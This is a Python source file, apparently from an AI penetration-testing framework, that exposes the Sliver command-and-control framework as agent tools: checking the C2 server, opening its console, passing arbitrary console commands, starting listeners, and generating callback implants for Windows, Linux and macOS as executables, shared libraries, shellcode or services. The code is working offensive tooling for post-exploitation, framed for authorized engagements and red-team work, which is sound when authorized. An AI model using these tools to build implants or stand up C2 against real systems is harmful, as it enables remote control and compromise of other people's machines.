"""Sliver C2 tools for the standalone sandbox console path.

The hosted Run uses the Sliver MCP companion. In the OSS self-hosted stack the
Sliver server runs as the opt-in ``c2-sliver`` workload and ``sliver-client`` is
pre-installed in the sandbox. These tools keep the console interaction on the
same persistent tmux session so agents get structured validation around the
commands documented in ``skills/standard/post-exploit/c2-sliver`` while the
actual execution still goes through the engagement sandbox.
"""

from __future__ import annotations

import json
import re
from typing import Any

from langchain_core.runnables import RunnableConfig
from langchain_core.tools import tool

from tecton.tools.bash.bash import bash as _bash_tool

_HOST_RE = re.compile(r"^[A-Za-z0-9._:-]{1,253}$")
_NAME_RE = re.compile(r"^[A-Za-z0-9._-]{1,64}$")
_SAFE_DIR_RE = re.compile(r"^/workspace/[A-Za-z0-9._/-]*$")

_LISTENER_PROTOCOLS = {"http", "https", "mtls", "dns", "wg"}
_IMPLANT_PROTOCOLS = {"http", "https", "mtls", "dns"}
_OS_TYPES = {"windows", "linux", "darwin"}
_ARCHES = {"amd64", "arm64", "386"}
_FORMATS = {"exe", "shared", "shellcode", "service"}


def _json(data: Any) -> str:
    return json.dumps(data, indent=2, default=str, ensure_ascii=False)


async def _run_bash(
    command: str,
    *,
    description: str,
    config: RunnableConfig,
    session: str = "main",
    is_input: bool = False,
    timeout: int = 120,
) -> str:
    coroutine = _bash_tool.coroutine
    if coroutine is None:
        raise RuntimeError("bash tool has no async implementation")
    return await coroutine(
        command=command,
        is_input=is_input,
        session=session,
        timeout=timeout,
        background=False,
        description=description,
        config=config,
    )


def _validate_single_line(command: str) -> str | None:
    if not command.strip():
        return "command must not be empty"
    if len(command) > 2000:
        return "command exceeds 2000 characters"
    if any(ch in command for ch in ("\n", "\r", "\x00")):
        return "command must be a single line without NUL bytes"
    return None


def _validate_endpoint(host: str, port: int) -> str | None:
    if not _HOST_RE.fullmatch(host):
        return "host must be a hostname or IP address"
    if not 1 <= port <= 65535:
        return "port must be between 1 and 65535"
    return None


@tool
async def sliver_c2_ready(*, config: RunnableConfig) -> str:
    """Check the standalone Sliver server reachability and operator config.

    WHEN TO USE: Before opening the Sliver console or generating implants.
    Reports whether ``c2-sliver:31337`` is reachable, whether the workspace
    operator config exists, and whether it has been imported into the sandbox
    client profile.
    """
    command = (
        "nc -z c2-sliver 31337 && echo C2_OK || echo C2_DOWN; "
        "test -f /workspace/.sliver-configs/tecton.cfg && echo CONFIG_PRESENT "
        "|| echo CONFIG_MISSING; "
        "ls ~/.sliver-client/configs/ 2>/dev/null | grep -q . "
        "&& echo CONFIG_IMPORTED || echo CONFIG_UNIMPORTED"
    )
    output = await _run_bash(
        command,
        description="Check Sliver C2 server readiness and operator config",
        config=config,
        timeout=20,
    )
    return _json(
        {
            "reachable": "C2_OK" in output,
            "operator_config_present": "CONFIG_PRESENT" in output,
            "operator_config_imported": "CONFIG_IMPORTED" in output,
            "output": output,
            "hint": ("Start the c2-sliver workload with ops_start('c2-sliver') if unreachable."),
        }
    )


@tool
async def sliver_console_open(*, config: RunnableConfig) -> str:
    """Open the interactive Sliver client console in tmux session ``c2``.

    WHEN TO USE: After ``sliver_c2_ready`` reports the server reachable and
    before sending Sliver commands. Imports the pre-generated workspace config
    when the sandbox client has no profile yet.
    """
    command = (
        "ls ~/.sliver-client/configs/ 2>/dev/null | grep -q . "
        "|| sliver-client import /workspace/.sliver-configs/tecton.cfg; "
        "sliver-client console"
    )
    output = await _run_bash(
        command,
        description="Open the Sliver client console in tmux session c2",
        config=config,
        session="c2",
        timeout=20,
    )
    return _json({"session": "c2", "output": output})


@tool
async def sliver_console_command(
    command: str,
    timeout: int = 120,
    *,
    config: RunnableConfig,
) -> str:
    """Send one command to the running Sliver console (tmux session ``c2``).

    WHEN TO USE: Listener setup, session/beacon inspection, and other Sliver
    console commands after ``sliver_console_open``. The command is sent as
    interactive input, so it must be a single line.

    Args:
        command: Sliver console command, e.g. ``sessions`` or ``beacons``.
        timeout: Seconds to wait for the console response.
    """
    problem = _validate_single_line(command)
    if problem:
        return _json({"error": problem})
    output = await _run_bash(
        command,
        description="Send a command to the Sliver C2 console",
        config=config,
        session="c2",
        is_input=True,
        timeout=timeout,
    )
    return _json({"command": command, "output": output})


@tool
async def sliver_start_listener(
    protocol: str,
    lhost: str = "0.0.0.0",
    lport: int = 443,
    domain: str = "",
    *,
    config: RunnableConfig,
) -> str:
    """Start a Sliver listener from the active console session.

    WHEN TO USE: Before generating an implant when no listener is active.
    Args:
        protocol: One of ``http``, ``https``, ``mtls``, ``dns``, ``wg``.
        lhost: Bind address or hostname.
        lport: Bind port.
        domain: Optional HTTPS domain for the listener.
    """
    proto = protocol.strip().lower()
    if proto not in _LISTENER_PROTOCOLS:
        return _json({"error": f"unsupported listener protocol: {protocol}"})
    host = lhost.strip()
    problem = _validate_endpoint(host, lport)
    if problem:
        return _json({"error": problem})
    domain = domain.strip()
    if domain and not _HOST_RE.fullmatch(domain):
        return _json({"error": "domain must be a hostname"})
    if proto == "dns":
        if not domain:
            return _json({"error": "dns listeners require domain"})
        command = f"dns --domains {domain} --lport {lport}"
    else:
        command = f"{proto} --lhost {host} --lport {lport}"
        if domain:
            command += f" --domain {domain}"
    output = await _run_bash(
        command,
        description=f"Start Sliver {proto} listener on {host}:{lport}",
        config=config,
        session="c2",
        is_input=True,
        timeout=60,
    )
    return _json({"sent": True, "command": command, "output": output})


@tool
async def sliver_generate_implant(
    os_type: str,
    arch: str,
    host: str,
    port: int = 8888,
    protocol: str = "mtls",
    output_dir: str = "/workspace/exploit/",
    name: str = "",
    format: str = "exe",
    *,
    config: RunnableConfig,
) -> str:
    """Generate a Sliver implant through the active console session.

    WHEN TO USE: After a matching listener is running and the engagement
    explicitly requires a C2 payload. Always writes under ``/workspace`` and
    keeps the skill's fast-build flags (``--skip-symbols``).

    Args:
        os_type: ``windows``, ``linux``, or ``darwin``.
        arch: ``amd64``, ``arm64``, or ``386``.
        host: Listener host/IP written into the implant callback address.
        port: Listener port.
        protocol: ``http``, ``https``, ``mtls``, or ``dns``.
        output_dir: Destination directory under ``/workspace``.
        name: Optional implant name.
        format: ``exe``, ``shared``, ``shellcode``, or ``service``.
    """
    target_os = os_type.strip().lower()
    target_arch = arch.strip().lower()
    proto = protocol.strip().lower()
    fmt = format.strip().lower()
    if target_os not in _OS_TYPES:
        return _json({"error": f"unsupported os_type: {os_type}"})
    if target_arch not in _ARCHES:
        return _json({"error": f"unsupported arch: {arch}"})
    if proto not in _IMPLANT_PROTOCOLS:
        return _json({"error": f"unsupported implant protocol: {protocol}"})
    if fmt not in _FORMATS:
        return _json({"error": f"unsupported format: {format}"})
    problem = _validate_endpoint(host.strip(), port)
    if problem:
        return _json({"error": problem})
    save_dir = output_dir.strip()
    if not _SAFE_DIR_RE.fullmatch(save_dir) or ".." in save_dir.split("/"):
        return _json({"error": "output_dir must be a safe path under /workspace"})
    if not save_dir.endswith("/"):
        save_dir += "/"
    implant_name = name.strip()
    if implant_name and not _NAME_RE.fullmatch(implant_name):
        return _json({"error": "name must contain only letters, digits, dot, dash, underscore"})

    endpoint = f"{host.strip()}:{port}"
    command = "generate"
    if implant_name:
        command += f" --name {implant_name}"
    command += f" --{proto} {endpoint}"
    command += f" --os {target_os} --arch {target_arch} --format {fmt}"
    command += f" --skip-symbols --save {save_dir}"
    output = await _run_bash(
        command,
        description=f"Generate Sliver {target_os}/{target_arch} implant into {save_dir}",
        config=config,
        session="c2",
        is_input=True,
        timeout=300,
    )
    return _json(
        {
            "sent": True,
            "command": command,
            "output_dir": save_dir,
            "output": output,
        }
    )


C2_SLIVER_TOOLS = [
    sliver_c2_ready,
    sliver_console_open,
    sliver_console_command,
    sliver_start_listener,
    sliver_generate_implant,
]
